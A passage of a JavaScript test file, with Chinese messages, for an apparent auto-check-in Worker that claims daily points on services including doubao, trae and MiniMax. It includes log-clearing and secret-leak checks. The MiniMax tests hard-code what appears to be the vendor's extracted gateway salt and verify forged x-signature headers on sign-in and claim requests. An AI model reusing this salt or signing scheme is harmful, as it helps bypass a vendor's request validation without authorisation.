  assert.ok(!tested.message.includes(CONFIG_SECRET), `测试结果泄露了配置 secret：${tested.message}`);
});

test("[doubao] checkin 步骤成本按最坏 6 次请求计（detail+report+checkin+复核）", () => {
  const step = findTool("doubao").steps.find((s) => s.id === "checkin");
  assert.equal(step.cost, 6);
});

test("[logs] 清空日志最终确认能越过已删幽灵键，不漏报 more", async () => {
  const base = fakeKv();
  const ghosts = [];
  const ghostKv = Object.create(base);
  ghostKv.delete = async function deleteGhost(key) {
    if (!ghosts.includes(key)) ghosts.push(key);
    return base.delete(key);
  };
  ghostKv.list = async function listWithGhosts({ prefix, cursor, limit }) {
    const page = await base.list({ prefix, cursor: undefined, limit: 1000 });
    const ghostNames = ghosts.filter((name) => String(name).startsWith(prefix));
    const live = page.keys.filter((entry) => !ghosts.includes(entry.name));
    const all = [...ghostNames.map((name) => ({ name })), ...live];
    const from = cursor ? Number(cursor) : 0;
    const width = Number.isFinite(limit) ? Math.max(1, limit) : 1000;
    const slice = all.slice(from, from + width);
    const next = from + width;
    return { keys: slice, list_complete: next >= all.length, cursor: next >= all.length ? null : String(next) };
  };
  for (let i = 0; i < CLEAR_BUDGET + 1; i += 1) {
    base.store.set(`v1:run:trae:${String(1000 + i)}:u`, "{}");
  }
  const res = await clearRunLog(envFor(ghostKv), "trae");
  assert.equal(res.deleted, CLEAR_BUDGET);
  assert.equal(res.more, true, "删满一轮后仍剩 1 条，最终确认必须报 more=true");
});


test("[minimax] 业务接口带网关签名：x-timestamp + x-signature = md5(ts + salt + body)", async () => {
  // 已知答案：用 Node 的 crypto 核对纯 JS MD5，防止 Worker 与测试环境算法不一致
  const ts = 1700000000;
  const salt = "I*7Cf%WZ#S&%1RlZJ&C2";
  const md5 = (text) => createHash("md5").update(text).digest("hex");
  assert.deepEqual(minimaxApi.signMinimaxRequest({ timestamp: ts, body: "" }), {
    "x-timestamp": String(ts),
    "x-signature": md5(`${ts}${salt}`),
  });
  assert.equal(minimaxApi.signMinimaxRequest({ timestamp: ts, body: "" })["x-signature"],
    "05064c6d0266350eeac121b673536c14", "与社区实测过的网关已知签名答案一致");
  assert.deepEqual(minimaxApi.signMinimaxRequest({ timestamp: ts, body: "{}" }), {
    "x-timestamp": String(ts),
    "x-signature": md5(`${ts}${salt}{}`),
  });

  const kv = fakeKv();
  seedMinimax(kv);
  const stub = stubUpstream({
    [MM_STATUS]: mmStatus(mmPanel()),
    [MM_CLAIM]: mmClaimOk({ points: 800 }),
    [MM_BALANCE]: mmBalanceOk(),
  });
  try {
    const { summary } = await minimaxTick(kv);
    const view = planOf(summary, "minimax").accounts[0];
    assert.equal(view.status, "claimed", view.message);
    for (const path of ["/minimax-cloud/api/v1/signin/status", "/minimax-cloud/api/v1/signin/claim", "/minimax-cloud/api/v1/credit/details"]) {
      const req = stub.seen.find((r) => r.path === path);
      assert.ok(req, `没发出 ${path}`);
      const headers = req.headers;
      assert.match(String(headers["x-timestamp"]), /^\d{10}$/, `${path} 缺 x-timestamp`);
      const rawBody = req.method === "POST" ? String(req.body ?? "{}") : "";
      assert.equal(headers["x-signature"], md5(`${headers["x-timestamp"]}${salt}${rawBody}`),
        `${path} 的 x-signature 与请求体对不上`);
    }
  } finally { stub.restore(); }
});

test("[minimax] 续期是标准 OAuth：account.minimax.cn/oauth2/token 不带网关签名头，业务请求照常签名", async () => {
  const kv = fakeKv();
  const now = cst(10);
  seedMinimax(kv, "mm-sign-refresh", { expiresAt: String(now - 10) });
  const stub = stubUpstream({
    [MM_TOKEN]: mmTokenOk(),
    [MM_STATUS]: mmStatus(mmPanel({ todayStatus: 3 })),
  });
  try {
    await minimaxTick(kv, now);
    const tokenReq = stub.seen.find((r) => r.path === "/oauth2/token");
    assert.ok(tokenReq, "过期账号应当续期");
    assert.equal(tokenReq.headers["x-signature"], undefined, "OAuth 续期接口不该带网关签名");
    const statusReq = stub.seen.find((r) => r.path === "/minimax-cloud/api/v1/signin/status");
    assert.ok(statusReq && statusReq.headers["x-signature"], "续期后的业务请求必须带签名");
  } finally { stub.restore(); }
});
